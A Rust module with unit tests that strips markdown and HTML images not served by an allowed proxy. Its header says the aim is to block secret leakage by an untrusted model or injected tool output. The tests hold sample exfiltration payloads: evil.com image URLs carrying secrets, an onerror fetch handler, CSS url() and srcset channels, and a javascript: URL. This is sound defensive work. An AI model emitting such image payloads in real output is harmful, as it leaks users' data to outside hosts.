//! Markdown image exfiltration sanitizer.
//!
//! Renderers fetch `![alt](url)` and `<img src="url">` automatically, so an untrusted model or
//! injected tool result can leak secrets through a URL. Only images served by the configured
//! proxy prefix survive; everything else is removed before the markdown is rendered.

fn byte_at(text: &str, index: usize) -> Option<u8> {
    text.as_bytes().get(index).copied()
}

/// Slice access that never panics on a bad range.
fn span(text: &str, start: usize, end: usize) -> &str {
    text.get(start..end).unwrap_or("")
}

fn eq_ci_at(text: &str, index: usize, needle: &[u8]) -> bool {
    text.as_bytes()
        .get(index..index.saturating_add(needle.len()))
        .is_some_and(|slice| slice.eq_ignore_ascii_case(needle))
}

fn contains_ci(text: &str, needle: &str) -> bool {
    text.to_ascii_lowercase()
        .contains(&needle.to_ascii_lowercase())
}

fn is_allowed(destination: &str, allowed_proxy_prefix: &str) -> bool {
    // An empty prefix must fail closed: an accidental blank configuration may not allow the
    // whole internet to receive requests from a renderer.
    !allowed_proxy_prefix.is_empty() && destination.starts_with(allowed_proxy_prefix)
}

struct ImageConstruct {
    end: usize,
    destination: Option<String>,
}

fn find_bracket_close(text: &str, open: usize) -> Option<usize> {
    let mut index = open + 1;
    let mut depth = 1usize;
    while index < text.len() {
        match byte_at(text, index) {
            Some(b'\\') => index += 2,
            Some(b'[') => {
                depth += 1;
                index += 1;
            }
            Some(b']') => {
                depth -= 1;
                if depth == 0 {
                    return Some(index);
                }
                index += 1;
            }
            Some(_) => index += 1,
            None => return None,
        }
    }
    None
}

fn find_paren_close(text: &str, open: usize) -> Option<(usize, usize)> {
    let mut index = open + 1;
    let mut depth = 1usize;
    let mut quote: Option<u8> = None;
    while index < text.len() {
        let byte = byte_at(text, index)?;
        if byte == b'\\' {
            index += 2;
            continue;
        }
        if let Some(quote_byte) = quote {
            if byte == quote_byte {
                quote = None;
            }
            index += 1;
            continue;
        }
        match byte {
            b'"' | b'\'' => {
                quote = Some(byte);
                index += 1;
            }
            b'(' => {
                depth += 1;
                index += 1;
            }
            b')' => {
                depth -= 1;
                if depth == 0 {
                    return Some((index, index + 1));
                }
                index += 1;
            }
            _ => index += 1,
        }
    }
    None
}

/// Extracts the first URL token from an inline image destination, honoring `<...>` form.
fn parse_destination(text: &str, from: usize, to: usize) -> Option<String> {
    let mut index = from;
    while index < to && byte_at(text, index).is_some_and(|byte| byte.is_ascii_whitespace()) {
        index += 1;
    }
    if byte_at(text, index) == Some(b'<') {
        let mut end = index + 1;
        while end < to && byte_at(text, end) != Some(b'>') {
            end += 1;
        }
        if end >= to {
            return None;
        }
        return Some(span(text, index + 1, end).to_owned());
    }
    let mut end = index;
    while end < to && !byte_at(text, end).is_some_and(|byte| byte.is_ascii_whitespace()) {
        end += 1;
    }
    if end == index {
        None
    } else {
        Some(span(text, index, end).to_owned())
    }
}

/// Parses `![alt](url)` and `![alt][ref]`. Reference images have no verifiable destination here,
/// so they are reported with no destination and get stripped.
fn find_image_construct(text: &str, start: usize) -> Option<ImageConstruct> {
    let mut index = start + 2;
    let mut depth = 1usize;
    let mut alt_end = None;
    while index < text.len() {
        match byte_at(text, index) {
            Some(b'\\') => index += 2,
            Some(b'[') => {
                depth += 1;
                index += 1;
            }
            Some(b']') => {
                depth -= 1;
                if depth == 0 {
                    alt_end = Some(index);
                    index += 1;
                    break;
                }
                index += 1;
            }
            Some(_) => index += 1,
            None => return None,
        }
    }
    let _alt_end = alt_end?;

    match byte_at(text, index) {
        Some(b'(') => {
            let (close, end) = find_paren_close(text, index)?;
            Some(ImageConstruct {
                end,
                destination: parse_destination(text, index + 1, close),
            })
        }
        Some(b'[') => {
            let close = find_bracket_close(text, index)?;
            Some(ImageConstruct {
                end: close + 1,
                destination: None,
            })
        }
        _ => None,
    }
}

fn is_img_tag_start(text: &str, start: usize) -> bool {
    eq_ci_at(text, start, b"<img")
        && byte_at(text, start + 4)
            .is_some_and(|byte| byte.is_ascii_whitespace() || byte == b'>' || byte == b'/')
}

fn find_tag_end(text: &str, start: usize) -> Option<usize> {
    let mut index = start + 1;
    let mut quote: Option<u8> = None;
    while index < text.len() {
        let byte = byte_at(text, index)?;
        if let Some(quote_byte) = quote {
            if byte == quote_byte {
                quote = None;
            }
            index += 1;
            continue;
        }
        match byte {
            b'"' | b'\'' => {
                quote = Some(byte);
                index += 1;
            }
            b'>' => return Some(index + 1),
            _ => index += 1,
        }
    }
    None
}

fn has_event_handler(inner: &str) -> bool {
    let lower = inner.to_ascii_lowercase();
    lower.match_indices("on").any(|(index, _)| {
        let before_ok = index == 0
            || lower
                .as_bytes()
                .get(index - 1)
                .is_some_and(|byte| byte.is_ascii_whitespace() || *byte == b'"' || *byte == b'\'');
        if !before_ok {
            return false;
        }
        let after = span(&lower, index + 2, lower.len());
        let name_len = after.bytes().take_while(u8::is_ascii_alphabetic).count();
        if name_len == 0 {
            return false;
        }
        span(after, name_len, after.len())
            .trim_start()
            .starts_with('=')
    })
}

fn find_src_value(inner: &str) -> Option<String> {
    for (index, _) in inner.as_bytes().iter().enumerate() {
        if !eq_ci_at(inner, index, b"src") {
            continue;
        }
        // `srcset` is not a `src` attribute and must not be mistaken for one.
        if eq_ci_at(inner, index + 3, b"set") {
            continue;
        }
        let boundary_ok = index == 0
            || inner
                .as_bytes()
                .get(index - 1)
                .is_some_and(|byte| byte.is_ascii_whitespace());
        if !boundary_ok {
            continue;
        }

        let mut cursor = index + 3;
        while byte_at(inner, cursor).is_some_and(|byte| byte.is_ascii_whitespace()) {
            cursor += 1;
        }
        if byte_at(inner, cursor) != Some(b'=') {
            continue;
        }
        cursor += 1;
        while byte_at(inner, cursor).is_some_and(|byte| byte.is_ascii_whitespace()) {
            cursor += 1;
        }

        match byte_at(inner, cursor) {
            Some(quote @ (b'"' | b'\'')) => {
                let value_start = cursor + 1;
                let mut end = value_start;
                while end < inner.len() && byte_at(inner, end) != Some(quote) {
                    end += 1;
                }
                if end >= inner.len() {
                    return None;
                }
                return Some(span(inner, value_start, end).to_owned());
            }
            Some(_) => {
                let value_start = cursor;
                let mut end = cursor;
                while end < inner.len()
                    && !byte_at(inner, end)
                        .is_some_and(|byte| byte.is_ascii_whitespace() || byte == b'>')
                {
                    end += 1;
                }
                return Some(span(inner, value_start, end).to_owned());
            }
            None => return None,
        }
    }
    None
}

fn img_tag_is_allowed(inner: &str, allowed_proxy_prefix: &str) -> bool {
    // `srcset`, inline CSS `url(...)`, and `on*` handlers are independent exfiltration/XSS
    // channels even when the primary `src` points at the proxy, so they fail closed.
    if contains_ci(inner, "srcset") || contains_ci(inner, "url(") || has_event_handler(inner) {
        return false;
    }
    find_src_value(inner).is_some_and(|src| is_allowed(&src, allowed_proxy_prefix))
}

/// Removes every markdown or HTML image whose destination is not served by
/// `allowed_proxy_prefix`. Escaped `![` sequences are preserved as ordinary text.
#[must_use]
pub fn sanitize_markdown_images(md: &str, allowed_proxy_prefix: &str) -> String {
    let mut output = String::with_capacity(md.len());
    let mut index = 0usize;

    while index < md.len() {
        if byte_at(md, index) == Some(b'\\') {
            let next_len = md
                .get(index + 1..)
                .and_then(|rest| rest.chars().next())
                .map_or(0, char::len_utf8);
            let advance = 1 + next_len;
            output.push_str(span(md, index, index + advance));
            index += advance;
            continue;
        }

        // Code spans are rendered verbatim, so image syntax inside them cannot exfiltrate and
        // should not be mangled.
        if byte_at(md, index) == Some(b'`') {
            let mut run_end = index;
            while byte_at(md, run_end) == Some(b'`') {
                run_end += 1;
            }
            let run_len = run_end - index;
            let mut search = run_end;
            let mut close_end = None;
            while search < md.len() {
                if byte_at(md, search) == Some(b'`') {
                    let mut candidate = search;
                    while byte_at(md, candidate) == Some(b'`') {
                        candidate += 1;
                    }
                    if candidate - search >= run_len {
                        close_end = Some(candidate);
                        break;
                    }
                    search = candidate;
                } else {
                    search += 1;
                }
            }
            if let Some(end) = close_end {
                output.push_str(span(md, index, end));
                index = end;
                continue;
            }
        }

        if byte_at(md, index) == Some(b'!')
            && byte_at(md, index + 1) == Some(b'[')
            && let Some(construct) = find_image_construct(md, index)
        {
            if construct
                .destination
                .as_deref()
                .is_some_and(|url| is_allowed(url, allowed_proxy_prefix))
            {
                output.push_str(span(md, index, construct.end));
            }
            index = construct.end;
            continue;
        }

        if byte_at(md, index) == Some(b'<')
            && is_img_tag_start(md, index)
            && let Some(end) = find_tag_end(md, index)
        {
            if img_tag_is_allowed(span(md, index + 1, end - 1), allowed_proxy_prefix) {
                output.push_str(span(md, index, end));
            }
            index = end;
            continue;
        }

        if let Some(ch) = md.get(index..).and_then(|rest| rest.chars().next()) {
            output.push(ch);
            index += ch.len_utf8();
        }
    }

    output
}

#[cfg(test)]
mod tests {
    use super::*;

    const PROXY: &str = "https://img-proxy.rantaiusercontent.com/";

    #[test]
    fn external_markdown_images_are_stripped() {
        let md = "Before ![leak](https://evil.com/leak?q=secret) after.";
        assert_eq!(sanitize_markdown_images(md, PROXY), "Before  after.");

        let md = "![x](http://evil.example/a.png)";
        assert_eq!(sanitize_markdown_images(md, PROXY), "");
    }

    #[test]
    fn allowed_proxy_markdown_images_pass_unchanged() {
        let md = format!("![chart]({PROXY}chart.png)");
        assert_eq!(sanitize_markdown_images(&md, PROXY), md);

        let md = format!("![chart](<{PROXY}chart.png> \"A chart\")");
        assert_eq!(sanitize_markdown_images(&md, PROXY), md);
    }

    #[test]
    fn html_img_tags_with_external_src_are_stripped() {
        let md = "<img src=\"https://evil.com/leak?q=secret\" alt=\"x\">";
        assert_eq!(sanitize_markdown_images(md, PROXY), "");

        let md = "<IMG SRC='http://evil.example/a.png' />";
        assert_eq!(sanitize_markdown_images(md, PROXY), "");

        let md = "<img src=https://evil.example/a.png>";
        assert_eq!(sanitize_markdown_images(md, PROXY), "");
    }

    #[test]
    fn allowed_html_img_tags_pass_unchanged() {
        let md = format!("<img src=\"{PROXY}logo.png\" alt=\"logo\">");
        assert_eq!(sanitize_markdown_images(&md, PROXY), md);

        let md = format!("<img class=\"thumb\" src='{PROXY}logo.png' />");
        assert_eq!(sanitize_markdown_images(&md, PROXY), md);
    }

    #[test]
    fn alternate_exfiltration_channels_are_neutralized() {
        let srcset =
            format!("<img src=\"{PROXY}ok.png\" srcset=\"https://evil.example/leak.png 2x\">");
        assert_eq!(sanitize_markdown_images(&srcset, PROXY), "");

        let handler =
            format!("<img src=\"{PROXY}ok.png\" onerror=\"fetch('https://evil.example')\">");
        assert_eq!(sanitize_markdown_images(&handler, PROXY), "");

        let css =
            format!("<img src=\"{PROXY}ok.png\" style=\"background:url(https://evil.example)\">");
        assert_eq!(sanitize_markdown_images(&css, PROXY), "");
    }

    #[test]
    fn reference_images_and_encoded_or_scheme_mismatched_urls_are_stripped() {
        assert_eq!(sanitize_markdown_images("![alt][ref]", PROXY), "");
        assert_eq!(
            sanitize_markdown_images(
                "![alt](HTTPS://IMG-PROXY.RANTAICONTENTUSER.COM/a.png)",
                PROXY
            ),
            ""
        );
        assert_eq!(
            sanitize_markdown_images("![alt](data:image/png;base64,xxx)", PROXY),
            ""
        );
        assert_eq!(
            sanitize_markdown_images("![alt](javascript:alert(1))", PROXY),
            ""
        );
    }

    #[test]
    fn multiple_images_are_handled_independently() {
        let md = format!(
            "![bad](https://evil.example/a.png) keep ![good]({PROXY}ok.png) \
             <img src=\"https://evil.example/b.png\"> tail"
        );
        assert_eq!(
            sanitize_markdown_images(&md, PROXY),
            format!(" keep ![good]({PROXY}ok.png)  tail")
        );
    }

    #[test]
    fn escaped_image_syntax_survives_as_text() {
        let md = r"\![alt](https://evil.example/a.png)";
        assert_eq!(sanitize_markdown_images(md, PROXY), md);
    }

    #[test]
    fn empty_prefix_and_empty_input_fail_closed() {
        assert_eq!(sanitize_markdown_images("", PROXY), "");
        assert_eq!(
            sanitize_markdown_images("![x](https://evil.example/a.png)", ""),
            ""
        );
        assert_eq!(
            sanitize_markdown_images("<img src=\"https://evil.example/a.png\">", ""),
            ""
        );
    }

    #[test]
    fn plain_links_and_text_are_untouched() {
        let md = "Read [docs](https://docs.example.com) and `![not](https://evil.example/a.png)`.";
        assert_eq!(sanitize_markdown_images(md, PROXY), md);
    }
}
